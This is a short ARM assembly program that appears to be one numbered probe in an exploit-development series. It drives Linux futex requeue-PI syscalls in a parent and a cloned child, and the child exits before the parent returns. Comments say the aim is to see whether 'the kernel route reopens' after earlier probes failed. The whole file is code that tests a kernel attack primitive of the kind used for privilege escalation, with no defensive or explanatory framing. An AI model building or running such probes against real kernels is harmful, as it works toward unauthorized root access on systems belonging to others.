.arm
.syntax unified
.global _start
@ c30: FULL requeue-PI handshake, but the CHILD EXITS before the parent returns.
@   This is the probe F124-F132 said was impossible. If it survives AND records
@   the requeue return code, the handshake is executable and the kernel route reopens.
@ res: 0c mmap 10 clone_ret 14 lockpi 18 requeue 1c child_wait 20 child_mark 24 child_ul 28 parent_done
_start:
    push {r4-r11, lr}
    mov r0, #0
    movw r1, #0x4000
    mov r2, #3
    mov r3, #0x22
    mvn r4, #0
    mov r5, #0
    stmdb sp!, {r4, r5}
    mov r7, #192
    svc #0
    add sp, sp, #8
    mov r11, r0
    mov r2, #0
    mov r3, #16
1:  str r2, [r11, r2]
    add r2, r2, #4
    subs r3, r3, #1
    bne 1b
    str r11, [r11, #0x0c]
    @ child wait timeout 2s at 0x100
    mov r2, #2
    str r2, [r11, #0x100]
    mov r2, #0
    str r2, [r11, #0x104]
    @ parent step sleep 300ms at 0x110
    mov r2, #0
    str r2, [r11, #0x110]
    movw r2, #0xA300
    movt r2, #0x11E1
    str r2, [r11, #0x114]
    @ parent post-requeue sleep 2s at 0x130 (so the child can finish and exit)
    mov r2, #2
    str r2, [r11, #0x130]
    mov r2, #0
    str r2, [r11, #0x134]
    @ parent: LOCK_PI(uaddr2) BEFORE cloning, so it owns the lock
    add r0, r11, #4
    mov r1, #6
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x14]
    @ clone child
    mov r0, #0
    movw r1, #0x0000
    movt r1, #0x0002
    mov r2, #3
    mov r3, #0x22
    mvn r4, #0
    mov r5, #0
    stmdb sp!, {r4, r5}
    mov r7, #192
    svc #0
    add sp, sp, #8
    mov r10, r0
    movw r6, #0x0000
    movt r6, #0x0002
    add r6, r10, r6
    movw r0, #0x0f00
    movt r0, #0x003d
    mov r1, r6
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r7, #120
    svc #0
    str r0, [r11, #0x10]
    cmp r0, #0
    beq child
    @ ---- PARENT
    add r0, r11, #0x110
    mov r1, #0
    mov r7, #162
    svc #0
    @ CMP_REQUEUE_PI(uaddr1=0, val=0, nr_wake=1, uaddr2=4, val3=0)
    add r0, r11, #0
    mov r1, #13
    mov r2, #0
    mov r3, #1
    add r4, r11, #4
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x18]
    @ let the child run, finish, and EXIT
    add r0, r11, #0x130
    mov r1, #0
    mov r7, #162
    svc #0
    mov r2, #1
    str r2, [r11, #0x28]
    mov r0, r11
    b out
child:
    movw r8, #0xBEEF
    movt r8, #0xDEAD
    str r8, [r11, #0x20]
    @ FUTEX_WAIT_REQUEUE_PI(uaddr1=0, val=0, timeout=0x100, uaddr2=4, val3=0)
    add r0, r11, #0
    mov r1, #9
    mov r2, #0
    add r3, r11, #0x100
    add r4, r11, #4
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x1c]
    @ child now owns the PI lock (or timed out). UNLOCK_PI, record, EXIT.
    add r0, r11, #4
    mov r1, #7
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x24]
    mov r0, #0
    mov r7, #1
    svc #0
out:
    pop {r4-r11, pc}
